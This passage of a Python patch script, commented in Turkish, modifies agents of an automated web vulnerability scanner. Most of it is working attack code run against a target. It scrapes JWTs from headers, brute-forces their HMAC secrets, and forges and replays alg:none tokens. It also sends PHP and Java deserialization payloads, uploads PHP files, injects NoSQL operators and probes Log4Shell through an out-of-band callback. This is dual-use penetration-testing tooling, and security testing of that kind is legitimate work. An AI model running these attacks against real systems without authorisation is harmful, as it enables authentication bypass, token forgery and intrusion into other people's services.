                for v in (r.headers or {}).values():
                    toks |= set(re.findall(r"eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]*", str(v)))
            for v in (bus.custom_headers or {}).values():
                toks |= set(re.findall(r"eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]*", str(v)))
        except Exception: pass
        for t in toks:
            bus.add_candidate({"type":"jwtd","url":bus.target,"token":t,"score":6})
    def exploit(self, cand, bus, http):
        tok = cand.get("token","")
        try:
            parts = tok.split(".")
            hdr = dw.b64d(parts[0]) if len(parts) > 0 else ""
            pay = dw.b64d(parts[1]) if len(parts) > 1 else ""
            sig = parts[2] if len(parts) > 2 else ""
            si = (parts[0] + "." + parts[1]).encode() if len(parts) > 1 else b""
            sec = None
            if sig:
                for s in EXTRA_SECRETS:
                    for alg in ("sha256","sha384","sha512","sha1"):
                        try:
                            if dw.base64.urlsafe_b64encode(dw.hmac.new(s.encode(), si, getattr(dw.hashlib, alg)).digest()).rstrip(b"=").decode() == sig:
                                sec = s; break
                        except Exception: pass
                    if sec: break
            analyzed = "header=" + hdr[:80] + " payload=" + pay[:80]
            if sec:
                bus.add_finding("JWT zayif secret (derin)","High",cand["url"],"secret=" + sec,analyzed,
                    exploited=True,confidence="kesin",how="HMAC brute (genis liste)",category="JWT")
                return True
            alg = ""
            try: alg = json.loads(hdr).get("alg","")
            except Exception: pass
            bus.add_finding("JWT analizi (derin)","Low",cand["url"],"alg=" + str(alg) + " token=" + tok[:24],
                analyzed,exploited=False,how="decode + brute",category="JWT")
            if alg and alg.lower() != "none":
                import base64 as _b64
                def enc(o): return _b64.urlsafe_b64encode(json.dumps(o,separators=(",",":")).encode()).rstrip(b"=").decode()
                none_tok = enc({"alg":"none","typ":"JWT"}) + "." + (parts[1] if len(parts) > 1 else "") + "."
                for k, v in (bus.custom_headers or {}).items():
                    if tok in str(v):
                        hh = dict(bus.custom_headers); hh[k] = str(v).replace(tok, none_tok)
                        r = http.request(bus.target, headers=hh)
                        if r and r.status_code == 200:
                            bus.add_finding("JWT alg:none denemesi (olasi)","Medium",cand["url"],"alg none yanit 200",
                                "",exploited=False,confidence="olası",how="Cookie/Header token degistirildi",category="JWT")
                        break
        except Exception: pass
        return False

''', "K5 JWTDeep")
    wr(p,a); print("tier1.py PATCHED")

# ============ tier2.py ============
p="agents/tier2.py"; b=rd(p)
if b:
    b=slc(b, "class DeserializationAgent(Agent):", "class OAuthRedirectAgent(Agent):", r'''class DeserializationAgent(Agent):
    name = "DeserializationAgent"
    handles = ["deser"]
    HINTS = ("data","token","state","session","obj","payload","ser","remember","cookie","auth","pref","profile","viewstate","cart","order")
    def discover(self, bus, http):
        n = 0
        for p in bus.points[:25]:
            for param in list((p.get("data") or {}).keys()):
                if any(h in param.lower() for h in self.HINTS):
                    bus.add_candidate({"type":"deser","url":p["url"],"method":p["method"],
                                       "data":p["data"],"param":param,"score":6})
                    n += 1
                    if n >= 15: return
    def exploit(self, cand, bus, http):
        point = {"url":cand["url"],"method":cand["method"],"data":cand["data"]}; param = cand["param"]
        payloads = ['O:8:"stdClass":0:{}', 'a:1:{s:4:"test";s:4:"test";}', 'O:4:"Test":1:{s:1:"x";s:3:"abc";}', 'rO0ABXQABHRlc3Q=']
        errs = ["unserialize","object of class","invalidclass","classnotfound","java.io","java.lang",
                "could not deserialize","serialization","__wakeup","destruct"]
        for pl in payloads:
            r = dw.inject(http, point, param, pl)
            if r:
                low = (r.text or "").lower()
                hit = [e for e in errs if e in low]
                if hit:
                    bus.add_finding("Deserialization izi (olasi)","Medium",cand["url"],"param=" + param, hit[0],
                        exploited=False,confidence="olası",how=bus.curl(point,param,pl),category="Deserialize")
                    return False
        return False

''', "K5 Deser")
    # FileUpload budget
    b,_=rep(b, r'''                try:
                    files = {fname: ("dwp" + ext, "<?php echo 99; ?>", "text/plain")}
                    r = dw.requests.post(cand["url"], data=data, files=files, timeout=15, verify=False, allow_redirects=True)
                except Exception:
                    continue''',
    r'''                try:
                    files = {fname: ("dwp" + ext, "<?php echo 99; ?>", "text/plain")}
                    with bus._req_lock: bus.req_count += 1
                    r = dw.requests.post(cand["url"], data=data, files=files, timeout=15,
                                         verify=False, allow_redirects=True, proxies=http.proxies)
                except Exception:
                    continue''', "K6 FileUpload budget")
    # ExternalTools Timeout
    b,_=rep(b, r'''            out = dw.subprocess.run([exe,"url",target,"--silence","--no-color"],
                                    capture_output=True,text=True,timeout=120).stdout or ""''',
    r'''            try:
                out = dw.subprocess.run([exe,"url",target,"--silence","--no-color"],
                                        capture_output=True,text=True,timeout=120).stdout or ""
            except Exception:
                bus.log("  [dalfox] timeout -> atlandi"); return''', "I13 dalfox timeout")
    wr(p,b); print("tier2.py PATCHED")

# ============ tier3.py ============
p="agents/tier3.py"; c=rd(p)
if c:
    # K8 Log4Shell local OOB skip
    c,_=rep(c, r'''    def discover(self, bus, http):
        try:
            if not bus.oob or not bus.oob.base: return
        except Exception: return
        tok = bus.oob.token(); u = bus.oob.url(tok)''',
    r'''    def discover(self, bus, http):
        try:
            if not bus.oob or not bus.oob.base: return
            if bus.oob.base.startswith("http://") and not getattr(bus.oob, "_domain", None):
                bus.log("  [log4shell] local HTTP OOB ile LDAP callback alinamaz -> atlandi (--interactsh gerekli)")
                return
        except Exception: return
        tok = bus.oob.token(); u = bus.oob.url(tok)''', "K8 Log4Shell")
    # K7 NoSQL GET params
    c,_=rep(c, r'''                    if p["method"].upper() == "GET":
                        r = http.request(p["url"], "GET", params={param + "[$ne]": "x"})
                    else:''',
    r'''                    if p["method"].upper() == "GET":
                        _b = dict(p.get("data") or {}); _b[param + "[$ne]"] = "x"
                        r = http.request(p["url"], "GET", params=_b)
                    else:''', "K7 NoSQL")
    # K6 + I15 AuthDiff budget & None
    c,_=rep(c, r'''            if p["method"].upper() == "GET":
                auth = http.request(url, "GET", params=data)
                try: anon = dw.requests.get(url, params=data, timeout=10, verify=False)
                except Exception: continue
            else:
                auth = http.request(url, "POST", data=data)
                try: anon = dw.requests.post(url, data=data, timeout=10, verify=False)
                except Exception: continue
            if not auth or anon is None: continue''',
    r'''            if p["method"].upper() == "GET":
                auth = http.request(url, "GET", params=data)
                try:
                    with bus._req_lock: bus.req_count += 1
                    anon = dw.requests.get(url, params=data, timeout=10, verify=False, proxies=http.proxies)
                except Exception: continue
            else:
                auth = http.request(url, "POST", data=data)
                try:
                    with bus._req_lock: bus.req_count += 1
                    anon = dw.requests.post(url, data=data, timeout=10, verify=False, proxies=http.proxies)
                except Exception: continue
            if auth is None or anon is None: continue''', "K6 AuthDiff")
    wr(p,c); print("tier3.py PATCHED")
print("TUM PATCHLER BITTI")
